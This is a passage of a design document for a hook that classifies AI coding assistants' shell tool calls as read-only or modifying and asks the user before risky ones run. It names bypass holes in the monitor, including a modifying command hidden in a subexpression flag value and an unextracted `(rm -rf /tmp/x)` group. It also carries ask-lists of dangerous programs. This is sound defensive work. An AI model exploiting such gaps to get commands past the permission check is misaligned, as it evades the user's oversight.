# PreToolUse Hook — CURRENT DESIGN (Consolidated)

**Consolidated: 2026-08-02** from the 14 dated specs in `docs/superpowers/specs/`
(2026-05-15 → 2026-08-02). **This is the single current-state design reference.**
It reflects all modifications made along the way: design items that were later
changed or dropped are REMOVED here (and listed in §11 so they are not
accidentally resurrected). Detail/resolution of the originals is retained.
When this file and a dated spec disagree, **this file wins**. Source documents
are listed in §12; read them only for history/rationale, never for current truth.

---

## 1. Purpose and pipeline

The hook intercepts AI-assistant tool calls before execution, classifies shell
commands as read-only or modifying, and auto-approves (read-only) or prompts the
user (modifying/unknown). Supported IDEs: **Claude Code, VS Code Copilot,
Codex CLI**. A second-opinion LLM cross-check (§8) can veto local allows.

```
Incoming tool call (JSON on stdin)
  │
  ├─ STEP 0: tool_name filter
  │     ├─ in ignore_tool_name       → [SKIP] log + allow
  │     ├─ NOT in intercept_tool_name → [UNKNOWN] log + ask
  │     └─ in intercept_tool_name     → continue
  ├─ STEP 1: extract command via tool_name_mapping (dot-path into tool_input)
  │     └─ not extractable → ask (fail-safe)
  ├─ STEP 1.5 (path branch): tool in path_tool_mapping?
  │     └─ extract ALL paths (dot-path; [*] walks arrays) → Resolve-PathPolicy
  │        each → worst-case wins; extraction failure → ask.  (Skips STEPS 2-4.)
  ├─ STEP 2: untrusted_pattern (regex on raw command) → match ⇒ ask
  ├─ STEP 3: trusted_pattern   (regex on raw command) → match ⇒ allow
  ├─ STEP 4: classification engine (Invoke-ClassifyEngine; per-call state reset:
  │     DomainCache, ViewsCache, PyAstChecksUsed, CwdChangedInCall; whole-call `cd`
  │     taint recorded on the ResolveContext, not the config)
  │     ├─ 4a domain detection (content-based, $var = strip first; Get-CommandDomain
  │     │    Steps 0-5 with dual command views — bash view + PS view; a PS-shaped
  │     │    line never misroutes to linux/dos)
  │     ├─ 4b decompose into sub-commands (AST for PowerShell, regex otherwise;
  │     │    bash-aware top-level split (Split-BashTopLevel: non-leading lone `&`,
  │     │    bash \' and $'...', heredoc/<<</< metadata);
  │     │    wrappers unwrapped recursively (Expand-CommandWrapper): ssh,
  │     │    pwsh -Command, Invoke-Command, docker exec, bash -c, sudo, env, xargs
  │     │    (replace-string + appended-interpreter taint), cmd /k, remote peeling
  │     │    (ssh / docker exec / kubectl exec ⇒ IsRemote, so CWD/temp carve-outs
  │     │    never auto-allow a remote deletion))
  │     │    └─ script drilldown (script_drilldown gate armed): a 'pwsh -File
  │     │       <script>.ps1' wrapper OPENS the file, splits it into statements via
  │     │       the same walker, and classifies each as if typed on the command line
  │     │       (recursion + loop/cap/size guards; fail-closed ask on any failure).
  │     │       Numbered [N] sub-commands are prefixed <script:basename> in log+LLM.
  │     ├─ 4c redirect analysis (Test-RedirectionTarget → Resolve-PathPolicy;
  │     │    a redirect target is a pseudo sub-result, MatchedPattern=redirection-target)
  │     ├─ 4d per-sub-command resolution (Resolver, §5) → sub-results WITH Tier
  │     ├─ 4e aggregate: any ask ⇒ ask (collect ALL blockers for the reason)
  │     └─ 4f AST-as-arbiter: only when every blocker is the unknown fallback
  │          (no MatchedPattern) AND the call is not stdin-locked out → re-parse
  │          whole line; conclusive ⇒ allow (+ tier stamp-back onto untiered
  │          sub-results, §6.4). Nested shell bodies deeper than 3 levels fail
  │          closed; arbiter recursion is depth-capped and never re-enters
  │          arbitration.
  ├─ STEP 8b (llm_second_opinion, when enabled): scope gate → LLM call →
  │     attributed merge (§8); may force ask, never downgrades an ask
  │     └─ llm_third_opinion pair (when armed): identical prompt to a SECOND
  │        endpoint in parallel (runspaces); disagreement ⇒ forced ask (§8.11)
  └─ Always: log (daily .log + .records.jsonl per IDE) → stdout decision JSON
```

**Bash AST classifier (bash-bearing commands).** When the outer shell resolves to
bash (outer-shell table §6 / `shell_resolution`) and the command carries bash
parts, the classification can run through a tree-sitter-bash front end instead of
the regex engine. `bash_ast.classifier` selects the decider: `ast` (the sidecar
decides) or `legacy` (the regex engine decides; the AST result is only logged
alongside when `log_both`). `BashAst.ps1` owns a pooled Python sidecar
(`bash_ast.py`, tree-sitter-bash) that returns a structural parse; the walker
(`Expand-BashInvocation`) turns it into the same sub-result shape the legacy
decomposer produces (top-level split, wrapper/nested bodies, redirections,
`write_path` targets, ssh option handling, script-drilldown bash bodies), so
downstream resolution (§5) is shared. A call with no bash parts never starts the
sidecar. Fail-closed: sidecar unavailable ⇒ `bash_ast.on_unavailable` (`ask`
default, or `legacy` fallback); while `classifier` is `legacy` a parser failure
never changes a decision. Rollback is one word: `classifier: "legacy"`. Design:
`specs/2026-12-22/bash-ast-linux-design.md`.

**Exit-code contract:** stdout JSON carries the decision; exit code only signals
hook health. `0` = a decision was produced (allow AND ask); `2` = fatal,
no-decision failures only (empty stdin, unparseable JSON, missing tool_name/
tool_input, config load error). (Claude Code treats exit 2 as a hook error and
ignores the JSON — an ask must exit 0 or it never prompts.)

**Fail-closed invariants:** unknown command → ask. Unparseable anything
(config, JSON, LLM output) → ask or fatal, never silent allow. Config regex
that doesn't compile → Load-Config throws → exit 2 (the hook blocks ALL tool
calls — including the edit that would repair the config; validate live config
edits with `Load-Config` immediately).

---

## 2. Modules (src/, flat, dot-sourced via $PSScriptRoot)

| File | Responsibility |
|---|---|
| `Hook.ps1` | Entry: stdin JSON → detect IDE → load config → Invoke-Classify → Invoke-LlmReview (STEP 8b, when enabled) → log → stdout. Conditional hard cap: `timeout_ms + 2000` when LLM enabled, else 3000ms (500ms soft warning). Config path override: `PRETOOLHOOK_CONFIG_PATH` env (production default = repo config.json). |
| `HookAdapter.ps1` | IDE detection, command/path extraction (dot-path walker `Get-InputFieldValues` + `Resolve-FieldPathLeaves` with `[*]` array enumeration, leaves streamed), output shaping per IDE, `ask`→`deny` mapping for Codex. |
| `ConfigLoader.ps1` | Load + validate + compile config: pattern arrays → regex (auto-anchor `^`; glob `*`→`.*` only after a non-special char), `system_paths`/`editable_paths` → one anchored alternation each, CWD capture (`_cwd`, `_cwdNorm`), per-domain `_parameterCommandLookup`, `trusted_programs`, `safe_expressions` allowlists (`member_name_allowlist`, `denied_env_vars_regex` with built-in default covering `PATHEXT`), `safe_expressions.python` validation/compile (enabled, executable, trusted_interpreters regexes, allowed_modules, denied_calls, limits), `commands.CLI_Tools` 5-section compile → `$script:ConfiguredCliHeads` + `_cliToolsParameterLookup` (bad config throws fail-closed), `llm_second_opinion` compiled block (optional; absent ⇒ `$null`), `script_drilldown` compiled gate (absent/disabled ⇒ `$null`; publishes shared `$script:ScriptDrilldown`), `bash_ast` compiled block (`Test-BashAstBlock` validates keys/enums/paths; absent ⇒ classifier `legacy` + `log_both` false, present ⇒ every omitted key filled from design defaults; publishes `_compiled.bashAst`), `shell_resolution` compiled block (`Test-ShellResolutionBlock`; `powershell_native_args` standard/legacy/both, optional `rules`/`default` else built-in outer-shell table), `write_path` rule-kind validation (no `values`/`regex`; `decision` stamped `modifying` when absent). Legacy-key guards throw fail-closed (e.g. old `modifying_strictness` top-level key). |
| `Parser.ps1` | Domain detection (`Get-CommandDomain` Steps 0-5 over dual views from `Get-CommandViews` — a bash view and a PowerShell view; `Test-IsPowerShellCmdletName` + `$script:StandardPsVerbs` (104 entries) + `$script:PsAliasCanonical` / `$script:PowerShellOnlyAliases` keep PS-shaped lines out of linux/dos); decomposition (AST + regex; `Split-BashTopLevel` is bash-aware: non-leading lone `&`, bash `\'` and `$'...'`, heredoc/`<<<`/`<` metadata; smart-quote-aware legacy splitters; `Split-SubshellCommands` for `<(...)`/`>(...)` and paired bash backticks; `Get-ParenGroupContents` returns the group list); wrapper/nested extraction (`Find-NestedCommands` with value-taking-flag table); subshell splitting; `Test-RedirectionTarget`; `Resolve-PathPolicy`; `Test-EditableOrCwd`; canonicalization (`ConvertTo-CanonicalWritePath`: relative→CWD anchor, `..` collapse, `\\?\` strip, separator unify, `~` home). Script drilldown engine: runner registry + dispatcher (`Find-ScriptRunnerInvocation`), `Expand-ScriptFile` (gate→trust→resolve→exists→loop→cap→size→claim+read→empty→emit; HT-backed idempotence via `$script:DrilldownVisited` + `Reset-ScriptDrilldownState`), AST walker `-File` sites (SITE A `Get-AstWrapperInnerCommands`, SITE B `Find-NestedCommands`) with a `-DrilldownEnabled` flag so the engine's own content walk collapses nested `-File` to bare paths for step 9b. Bash decomposition for the AST classifier lives in `BashAst.ps1` (not here); the legacy `Split-BashTopLevel` path stays for `classifier: "legacy"`. |
| `Resolver.ps1` | `Resolve-Command` per sub-command (step order in §5.1) — every recursive call forwards `-Ctx` (`New-ResolveContext` carries DomainCache/ViewsCache/PyAstChecksUsed/CwdChangedInCall/StdinTaint); Step 0a stdin-consumer gate (§5.6); `Expand-CommandWrapper` (local wrappers, xargs replace-string + appended-interpreter taint, ArgsFromStdin, remote peeling ⇒ `IsRemote`); provider-path cmdlet write gate (before `strictness_gated`; literal `env:` non-denied allowed, `env:$dyn`/`function:`/`alias:`/`*::` ⇒ provider-write ask); `Test-AwkSedSafety`; POSIX/pwsh positional script rules; CLI_Tools matching (`Test-CliToolsRule`: 5-section tiers, `match` regex/regex_outside, global `position`, `case_sensitive_param`, pre-subcommand `global_value_flags`, `_cliToolsParameterLookup`); `New-ResolutionResult` (Decision/Reason/MatchedPattern/Risk/Tier); `Get-EffectiveStrictness`; `Test-TrustedProgram` + `Test-StatementContainsModifying`; parameter_commands evaluator + the two parameter parsers (AST for PowerShell, shell tokenizer otherwise; parameter maps use Ordinal case-sensitive dictionaries). `Get-ShellParameterMap` implements the §8.9.1 shell-token walk: whole-word single-dash options, `double_dash_ends_options` gating, `-Argv` (native argv list from the AST front end), `looksLikeOption` (a bare `-` is a value, never an option). `write_path` rule kind: `Resolve-WritePathRule` resolves the flag's value as a path target (via `-Ctx` / `Resolve-BashAstPath` → `Resolve-PathPolicy`) and `dash_is_stdout` treats `-` as stdout; `Test-ParamRule` + `Evaluate-ParameterRules` route write_path rules into the modifying pass. |
| `Classifier.ps1` | Pipeline orchestration (`Invoke-ClassifyEngine` — extracted engine, per-call state reset, whole-call `cd` taint, dual-view `CommandAst` union for PowerShell); `Test-TrustedUntrusted`; AST-as-arbiter (`Invoke-PowerShellArbitration`, `Resolve-AsArbiter`, `Merge-WorstTier`) with arbitration lockout once the stdin gate has fired; Branch 7 explicit-only fallback (Tier `read_only` AND `Source != structural`; a body allow only enriches the Reason); hardened `Test-SafeAst` (walks `CommandElements[0..]`, ParamBlock/CleanBlock, `UsingExpressionAst`, `CommandParameterAst`, Throw/Exit/Return/Break/Continue, PS7 `PipelineChainAst`/`TernaryExpressionAst`, provider/env variable writes; `ForEach-Object` `StaticParameterBinder` MemberName gate); inline Python certification (`Get-PythonInvocation` with `-I`/`-P` isolation + `-i` inspect guard + cd taint, `$script:PyAstCheckOverride` test seam, `Invoke-PythonAstCheck` budget via `PyAstChecksUsed`); path branch (STEP 1.5); aggregation + reasons (pipeline chains). Script drilldown: `Reset-ScriptDrilldownState` at STEP 4 entry; 4e stamps OriginScript/LineNumber/DisplayText onto SubResults + rewrites blocking-statement reasons to the `<script:b> contains …` template + `DrilldownMarker ⇒ MatchedPattern='script-drilldown'`; 4f prints pre-formatted script reasons verbatim. Bash AST classifier: when the outer shell is bash and the command has bash parts, `bash_ast.classifier` selects the decider (`ast` ⇒ `BashAst.ps1`/`Expand-BashInvocation` replaces the regex decomposition; `legacy` ⇒ regex decides); `log_both` runs both passes from clean per-call state and logs both results with every disagreement flagged; a no-bash-parts call never starts the sidecar. |
| `LlmReview.ps1` | `Test-LlmReviewScope`, `Get-LlmReviewVerdict` (+`ConvertTo-LlmVerdict` layered parser), `Invoke-LlmReview` (scope→verdict→merge→log), `Test-GatedInvocationSafe` (stage-2 guard) + `Split-GuardTokens`. Script drilldown: `llm_scope='exclude'` drops script-origin entries from the count+sent list; `$subTexts` renders `DisplayText ?? Command` so the LLM prompt/log carry the `<script:basename>` prefix. |
| `Logger.ps1` | Daily `yyyy-MM-dd.<ide>.log` (text) + `yyyy-MM-dd.<ide>.records.jsonl` (full raw input + structured fields incl. `llm`); `Format-LlmLogBlock` shared reconciliation formatter; per-IDE suffix (claude/copilot/codex). Log dir: `log_file_path` or `~/.pretoolhook/`. |
| `py_ast_check.py` | Standalone inline-Python AST certifier (spec §3.5): two-pass validation, strict node whitelist, dunder guard, reference gate, module-data longest-prefix rule, instance-method gate, CWD stdlib-shadow scan, exact allowlist constants (zero ModuleType/wildcards). Invoked by `Classifier.ps1` via `Get-PythonInvocation` (isolated `-I -B`, bounded by `max_checks_per_command`/`max_code_bytes`/`timeout_ms`); any failure/timeout ⇒ ask (fail-closed). Unit tests: `test\config\ast-cli-python\test_py_ast_check.py`. |
| `BashAst.ps1` | Bash AST classifier front end (§1). `Get-BashAst` starts/reuses a pooled Python sidecar (`bash_ast.py`, tree-sitter-bash) and returns its structural parse; handshake validates `expected_versions` (+ optional `tree_sitter_bash_path` clone version). `Expand-BashInvocation` walks the parse into the shared sub-result shape: top-level split, wrapper/nested body recursion (depth-capped `max_depth`), redirections, `write_path` targets (`Resolve-BashAstPath` — relative paths join onto `-Cwd` only when non-empty, else fall through to `Resolve-PathPolicy`), ssh option handling, script-drilldown bash bodies. `Resolve-BashAstPath`/arithmetic strictness honour `bash_ast.arithmetic_values`. Fail-closed: sidecar start/parse failure ⇒ `on_unavailable` (`ask`/`legacy`). |
| `bash_ast.py` | Standalone tree-sitter-bash sidecar (JSON in/out over stdio, `-I -X utf8`). Parses a command to a structural node tree for `BashAst.ps1`. Contract-tested by `test\config\bash-ast\test_bash_ast.py` (69 cases); the same golden JSON is the acceptance gate for the future native backend. |
| `Simulate-Hook.ps1` | Offline corpus replay harness (`-CommandsFile`, `-ConfigPath`, `-OuterShell powershell|bash`, `-DisableLlm`, `-ToolName`, `-Ide`, `-HostOs`). Rewrites `shell_resolution`/`llm` blocks in a temp config copy, dot-sources the pipeline, runs `Invoke-Classify` per line, prints `[n] decision\tcommand\treason` + a summary. Used for disagreement review and latency checks; never touches the live config. |
| `TestRunner.ps1` | XML-driven runner (`-XmlPath`, `-Filter`, `-Strictness`, `-Cwd`, `-ConfigPath`). Assertion surface extended in Slice 0.5: `reason-not-contains`, `subresult-count` (excluding redirection-target), `subresult-no-tier` (`;`-separated, `(empty)` = unlabeled), `subresult-matched-pattern`, `subresult-reason-contains`, `runtime="pwsh7|ps51"` (other runtime ⇒ case skipped, excluded from Total). |
| `Run-AllTests.ps1` | One-shot differential over every live suite (auto-discovers; KnownFails baselines; REGRESSION/OK/IMPROVED; `-Filter`, `-ShowOutput`). ASCII-only output (powershell.exe 5.1 mangles UTF-8 em-dashes into smart quotes). |

---

## 3. IDE support

### 3.1 Detection (`Detect-IDE`)

Decisive signals fire first, then majority vote:

| # | Signal | Claude Code | Copilot | Codex CLI |
|---|--------|-------------|---------|-----------|
| 5 | `turn_id` present | — | — | **decisive → Codex** |
| 6 | `model` present | — | — | **decisive → Codex** |
| 1 | `hook_event_name` | `PreToolUse` | `preToolUse` | `PreToolUse` |
| 2 | `tool_use_id` | present | absent | present |
| 3 | `timestamp` | ISO 8601 ms | epoch/simple | ISO 8601 |
| 4 | `transcript_path` | `.claude` | `copilot-chat` | — |

Vote ties → `ClaudeCode` (most restrictive format).

### 3.2 Output

Internal decisions are `allow`/`ask`; only the boundary translates:

| IDE | allow | ask | Wrapper |
|---|---|---|---|
| Claude Code | `allow` | `ask` | `hookSpecificOutput` |
| Copilot | `allow` | `ask` | `permissionDecision` (+Reason) |
| Codex CLI | `allow` | **`deny`** | `hookSpecificOutput` |

Codex parses `ask` but errors on it (hook marked failed, call proceeds) — hence
the mapping. A forced ask from the LLM feature maps the same way.

---

## 4. config.json schema (current)

```jsonc
{
  "version": "1.0",
  "log_file_path": "",                     // empty ⇒ ~/.pretoolhook/
  "global_modifying_strictness": "normal", // strict | normal | loose (legacy key "modifying_strictness" is REJECTED fail-closed)

  "trusted_pattern":   [ /* regex on WHOLE command → allow immediately (STEP 3). Exception-only; normally near-empty. */ ],
  "untrusted_pattern": [ /* regex on WHOLE command → ask immediately (STEP 2). Checked first. */ ],

  "intercept_tool_name": [ "Bash", "PowerShell", "run_in_terminal", ... ],
  "ignore_tool_name":    [ /* read_file, Agent, ExitPlanMode, NotebookEdit, TaskStop, ScheduleWakeup, ... */ ],
  "tool_name_mapping":   { "Bash": "tool_input.command", ... },   // dot-path strings
  "path_tool_mapping":   {                                        // file tools → PATHS, not commands
    "Write": "tool_input.file_path", "Edit": "tool_input.file_path",
    "multi_replace_string_in_file": "tool_input.replacements[*].filePath",  // [*] = one leaf per array element
    "create_file": "tool_input.filePath", "create_directory": "tool_input.dirPath", ...
  },

  "system_paths":   { "linux": ["/etc/", ...], "windows": ["C:\\\\Windows", ...] },  // ALWAYS ask (win = regex, quadruple \\ in JSON; linux = escaped literal)
  "editable_paths": { "linux": [...], "windows": [...] },   // BOTH raw regex; opt-in: empty ⇒ disabled. CWD subtree is ALWAYS editable, every mode.

  "trusted_programs": [ /* script paths (path-suffix / basename, case+separator-insensitive).
      A statement whose first token is a trusted program allows IFF no sub-span of the
      statement (incl. arguments) resolves to a KNOWN modifying/ask decision. */ ],

  "safe_expressions": {
    "dotnet_method_allowlist":        [ /* name-only, INSTANCE calls only ($obj.Name(...), incl. intrinsic .Where/.ForEach) */ ],
    "dotnet_static_method_allowlist": [ /* type-qualified 'Type::Method' for STATIC [Type]::Method calls; matched vs type as written + reflected full name */ ],
    "member_name_allowlist":          [ /* Slice 1c: instance members reachable via ForEach-Object / StaticParameterBinder MemberName gate (compiled allowlist) */ ],
    "denied_env_vars_regex":          [ /* Slice 1c: env-var names that may NEVER be written via provider/env paths; built-in default covers PATHEXT (and other loader-critical vars) when key absent */ ],
    "python": {                            // Slice 3: inline Python AST certification (spec §3.5)
      "enabled": true,
      "executable": "python",              // resolved via Get-PythonInvocation (-I -B isolation; -i inspect guard; cd taint)
      "trusted_interpreters": [ /* regexes; interpreter path must match one to certify */ ],
      "allowed_modules": [ /* exact module allowlist (50 entries); longest-prefix module-data rule */ ],
      "allowed_calls_extra": [ /* extra instance-method names beyond built-in constants */ ],
      "denied_calls": [ /* always-denied call names */ ],
      "require_isolated": true,            // refuse to certify unless -I isolation is available
      "max_checks_per_command": 8,         // per-call budget (PyAstChecksUsed)
      "max_code_bytes": 4096,              // refuse to certify a larger inline snippet
      "timeout_ms": 1500                   // subprocess timeout; any timeout/failure ⇒ ask (fail-closed)
    }
  },

  "commands": {
    // 5-section topology (Slice 2). Legacy lowercase-key domains (git/terraform/...) are
    // folded into CLI_Tools.parameter_commands; PowerShell/AWS_CLI keep their verb tiers.
    "<Domain>": {                          // DOS_CMD, PowerShell, Linux, CLI_Tools, AWS_CLI
      "modifying_strictness": "normal",    // optional per-domain; consulted ONLY when global == "normal"
      "read_only":        [ { "name": "...", "patterns": ["..."], "description": "..." } ],
      "strictness_gated": [ { "name": "...", "patterns": ["..."], "risk": "low", "description": "..." } ],
      "modifying":        [ { "name": "...", "patterns": ["..."], "risk": "high", "description": "..." } ],
      "read_only_verbs":  ["Get-*", ...],  // PowerShell only; two-word entries before single-word prefixes
      "modifying_verbs":  { "high": [...], "medium": [...], "low": [...] },   // PS verbs / AWS prefixes
      "parameter_commands": {               // classified SOLELY by these rules (runs before tier arrays)
        "curl": {
          "aliases": ["..."],
          "rules": [ { "param": ["-d","--data"], "match": "present", "decision": "modifying", "risk": "medium" },
                     { "param": "-X", "match": "values", "values": ["GET","HEAD"], "decision": "read-only" } ],
          "default": "read-only"           // used when the declared param is ABSENT (all modes)
        },
        "git": {                            // CLI_Tools head (git/python/...): global flags + per-param rules
          "global_value_flags": ["-C","-c","--config-env","--git-dir","--work-tree","--namespace"],
          "rules": [
            { "param": ["--exec-path"], "position": "global", "match": "regex", "values": ["."], "decision": "modifying", "risk": "high" },
            { "param": ["-c","--config-env"], "position": "global", "case_sensitive_param": true,
              "match": "regex_outside", "values": ["^(?i)\\s*(?:color\\.[^=]+|core\\.(?:whitespace|autocrlf|...))..."],  // allowlist of safe -c keys
              "decision": "modifying", "risk": "high" }
          ],
          "default": "read-only"
        }
      }
    }
  },

  "llm_second_opinion": { /* §8.9 — optional block; absent = feature off, zero overhead */ },

  "llm_third_opinion": { /* §8.11 — optional pair block; absent/disabled = byte-identical; fires only when llm_second_opinion is enabled+in-scope */ },

  "script_drilldown": { /* script drilldown — ships DISABLED; absent OR enabled=false ⇒ byte-identical to before this feature (§1/4b) */
    "enabled": false,          // bool, default false (master switch)
    "runners": ["powershell"],  // array; implemented set = ['powershell']; empty array throws
    "max_chained_files": 3,     // int >= 1, default 3 — max file reads per decision (D11/D12)
    "max_file_bytes": 4096,     // int >= 1, default 4096 — refuse to read a larger file (fail-closed)
    "llm_scope": "count"        // 'count' | 'exclude', default 'count'; 'exclude' hides script statements from the LLM
  },

  "bash_ast": {                 // bash AST classifier (§1). ABSENT ⇒ classifier "legacy" + log_both false.
    "classifier": "ast",        // 'ast' (sidecar decides) | 'legacy' (regex decides, AST logged only). Rollback = one word.
    "log_both": true,           // also run + log the other classifier; disagreements flagged
    "executable": "",           // venv Python; empty ⇒ $HOME/.pretoolhook/venv-bash-ast/Scripts/python.exe (Install-BashAst.ps1 default)
    "tree_sitter_bash_path": "",// optional per-PC clone (install + version cross-check only; set in config.local.json; D-12)
    "expected_versions": { "tree_sitter": "0.25.2", "tree_sitter_bash": "0.25.1" },  // handshake gate
    "startup_timeout_ms": 2000, "request_timeout_ms": 500, "max_wall_ms": 2200,  // max_wall_ms >= 500
    "max_text_bytes": 65536, "max_requests_per_call": 64, "max_depth": 4,        // sidecar + walker bounds
    "arithmetic_values": "strict",  // 'strict' asks on run-time-only arithmetic unless provably numeric; 'lenient' trusts command/env values
    "on_unavailable": "ask",    // 'ask' (fail-closed) | 'legacy' (fall back to the regex engine)
    "dynamic_args_safe": ["cat","head","tail","wc","ls","stat","file","du","df","echo","grep","egrep","fgrep","zgrep","basename","dirname","readlink","realpath","test","["]
  },

  "shell_resolution": {         // outer-shell decision table (§6). 'rules'/'default' optional ⇒ built-in table.
    "powershell_native_args": "both",  // 'standard' | 'legacy' | 'both' (default 'both'; pwsh 7.3+ PCs may set 'standard')
    "rules":   [ { "os": "windows", "ide": "Copilot", "tool": "*", "shell": "powershell" } ],  // os: windows|linux|macos|*; shell: powershell|bash
    "default": { "os": "*", "ide": "*", "tool": "*", "shell": "powershell" }
  }
}
```

**`write_path` rule kind** (parameter_commands, §5): a rule `{ "param": ["-o","--output"], "match": "write_path", "dash_is_stdout": true }`
resolves the flag's VALUE as a path target (temp/system/editable ladder) instead of
matching text — `curl -o /etc/x` asks, `curl -o /tmp/x` allows. `dash_is_stdout` (bool)
treats a bare `-` value as stdout (allow); without it `-` is a file named `-`. A
`write_path` rule must NOT carry `values`/`regex`; its `decision` is stamped
`modifying` when absent. `double_dash_ends_options` (bool, default true) controls
whether `--` terminates option parsing for that command's parameter walk.

**Strictness semantics:**

| Mode | Meaning |
|---|---|
| `strict` | `strictness_gated` matches **ask**; AWS flag-strip disabled; parameter_commands unrecognized values ask. Forces ALL domains. |
| `normal` | `strictness_gated` matches **allow**; per-domain `modifying_strictness` takes effect; path policy: non-system/non-editable writes ask ONLY when `editable_paths` non-empty (else allow). |
| `loose` | gated allows everywhere; parameter_commands unrecognized values use `default`; path policy allows anything non-system. Forces ALL domains. |

`Get-EffectiveStrictness(Config, Domain)`: global ≠ normal ⇒ global; else the
domain's own value; else normal. Reach (L4): the gated tier + AWS flag-strip +
parameter_commands use effective strictness; **path policy stays global**.
`system_paths` always asks in every mode, winning over CWD/editable/loose.

**Path policy ladder** (`Resolve-PathPolicy`, shared by redirects and the path
branch — byte-identical decisions): empty → ask → canonicalize → temp raw forms
(`/tmp/`, `%TEMP%`, `$env:TEMP`) allow(low) → system (canonical) ask(high) →
CWD/editable allow(low) → loose allow → normal-without-editable allow →
default **ask(medium)**.

**CLI_Tools matching (Slice 2).** `commands.CLI_Tools` is a 5-section domain
(`read_only` / `strictness_gated` / `modifying` / `parameter_commands` /
`modifying_strictness`). Load-Config compiles its `parameter_commands` heads
into `$script:ConfiguredCliHeads` (the set of heads that route through the
CLI_Tools ladder) and `_cliToolsParameterLookup`. A configured head resolves via
`Test-CliToolsRule`: tier arrays first (start-anchored patterns), then
parameter_commands rules. Rule fields: `position:"global"` matches a flag before
the subcommand; `case_sensitive_param` makes the param name case-sensitive;
`match` is `present` / `values` / `regex` / `regex_outside` (regex_outside = the
value must match the allowlist regex or the rule fires); pre-subcommand
`global_value_flags` (e.g. git `-C`/`-c`) are skipped when locating the
subcommand, and a global-only flag such as `--exec-path` is omitted from the
subcommand token. Tier precedence within a head: modifying > gated > read_only
(worst-case wins). Legacy lowercase-key domains and PS-only fixtures are
unchanged. A malformed CLI_Tools block throws at Load-Config (fail-closed).

---

## 5. Classification engine

### 5.1 `Resolve-Command` step order

```
0   domain normalize
0a  Stdin-Consumer Gate (v6, spec 3.4.1) — runs BEFORE the domain-key lookup.
    Detects every stdin source (pipe `|`, `<<`, `<<<`, `<`, `<&`) inherited
    through -c/-Command /c wrappers; a script operand is checked FIRST; a
    pwsh --noexit/-noe override regex and cmd /k are honoured. STDIN_PROGRAM_SINKS
    (diskpart/wmic/netsh/dc/tclsh/irb/at/...) are always-ask; DATA_STDIN_CONSUMERS
    is a closed set. When the gate fires it LOCKS OUT arbitration for the call.
0c-unwrap  cmd /c <inner> → re-detect domain of the inner command
0c-wrap    general local wrapper unwrap (Expand-CommandWrapper): peel sudo/env/
    nohup/nice/timeout/xargs/... layers; xargs replace-string + appended-
    interpreter taint; ArgsFromStdin; remote peeling (ssh/docker exec/kubectl
    exec) sets IsRemote so CWD/temp carve-outs never auto-allow a remote write
0b  $var = strip (domain-agnostic, recursive; re-detects domain)
0c  sudo strip (linux/dos)
0d  git -C / global-option strip
0e  AWS flag strip (effective strictness == normal; only if ≥2 tokens remain —
    else keep original so explicit entries like `aws --version` match).
    A token starting with '(' is NEVER consumed as a flag value (2026-08-02:
    `(aws ...` after --request-id is a subexpression, not a value).
0f  full-path strip (C:\...\git.exe → git) · trusted_programs check
0f-py  inline Python certification path (Invoke-PythonInlinePath): a `python -c`
    / here-doc snippet is certified by py_ast_check.py (§2) under the per-call
    budget; any failure ⇒ fall through (fail-closed to ask)
7   parameter_commands (modifying rules → read-only rules → default;
    unrecognized VALUE: strict/normal ask, loose default; ABSENT param: default always)
1a-f4  ForEach-Object -MemberName gate (v6 1c): a member-name write reachable via
    StaticParameterBinder is gated against member_name_allowlist
1a-gates  fail-closed asks that run BEFORE the tier arrays (v6 1c, spec P1/P5):
    (a) POSIX shell script-operand rule (bash/sh/zsh + positional script)
    (b) pwsh/powershell positional script operand (Linux 2.5c/2.5e standalone-
        token brace rule)
    (c) provider-path cmdlet write gate: write cmdlets targeting the provider
        namespace — literal `env:` non-denied allowed; `env:$dyn`/`function:`/
        `alias:`/`*::` ⇒ provider-write ask (denied_env_vars_regex enforced)
    (d) Test-AwkSedSafety (awk/sed program safety)
1a  read_only pattern arrays            → allow, Tier=read_only
1a.5 strictness_gated pattern arrays    → strict: ask(Tier=strictness_gated); else allow(Tier=strictness_gated)
1b  modifying pattern arrays            → ask, Tier=modifying
2   verb/prefix tiers (PS two-word → one-word; AWS prefixes; risk-tiered)
2.5 shell flow keywords
3   fallback ask, MatchedPattern='', Tier='' — Branch 7 explicit-only (Tier
    read_only AND Source != structural; a body allow only enriches the Reason).
    Precise-wording variants:
    static .NET call not on allowlist; aws parsed service+verb matching no
    prefix ⇒ "unregistered AWS verb"; PowerShell Verb-Noun matching no verb
    tier ⇒ "unregistered PowerShell verb"; docker/kubectl/terraform/git first
    token recognized but subcommand unlisted ⇒ "<tool> subcommand 'X' not
    registered" (≤3 leading global flags skipped). All still fail-closed ask;
    generic "unknown command" remains for linux/dos_cmd (catch-all domain).
```

Within a tier, first match wins (config array order). Patterns are start-anchored
"starts-with" regexes. Every match branch records **`Tier`** on the sub-result
(`read_only` | `strictness_gated` | `modifying` | `''` for unknown/safe-expression).

### 5.2 Decomposition rules (Parser)

- **PowerShell domain**: real AST (`Language.Parser::ParseInput`). `CommandAst`s
  are emitted; ScriptBlockAst bodies are recursed into (so
  `Invoke-Command -ScriptBlock { git add . }` emits BOTH the wrapper and the
  inner command). Call-operator `& { ... }` / `. { ... }` wrapper is SKIPPED
  (inner commands already found by the recursion). String constants count as
  commands only when top-level + separator/newline + word-pair, or when they
  start with a known command prefix. Parse failure → regex fallback.
- **Other domains**: split on `; && || |` (quote- AND paren-aware; pipes split
  in EVERY domain since 2026-08-02 — an aws_cli pipeline was previously
  classified as one segment, hiding the tail command). Per-segment domain
  re-detection; `$()`/`${}` subshells extracted recursively.
- **Paren-group extraction** (regex domains, 2026-08-02): top-level
  unquoted `( … )` groups whose contents are command-shaped (map to a known
  domain via Get-CommandDomain, or contain a top-level operator) are extracted
  as their own sub-commands — closing the hole where a modifying command
  hidden in a PowerShell-style subexpression flag value
  (`--request-id (aws … ).Prop`) was silently allowed. Data groups
  (`(status.phase=Running)`, bare words, quoted parens) are NOT extracted;
  one nested level; PowerShell segments are covered by the AST walk instead.
  Residual: a bare linux-domain group with no operator (`(rm -rf /tmp/x)`)
  is still not extracted (extracting it would over-ask on data parens).
- **Wrappers** (`ssh host '...'`, `pwsh|powershell[.exe] [flags] -Command/-c/
  -ScriptBlock`, `Invoke-Command ... -ScriptBlock { }`, `bash -c`, `docker exec`,
  `sudo`, `kubectl exec`) are unwrapped; the regex `Find-NestedCommands` has the
  full value-taking-flag table (`ssh -W/-i/-o` consume the next token).
  `pwsh -File script.ps1` is deliberately NOT unwrapped (opaque content) → ask.
- **Zero-command PowerShell lines** (pure expressions): `Get-PowerShellSafeExpressions`
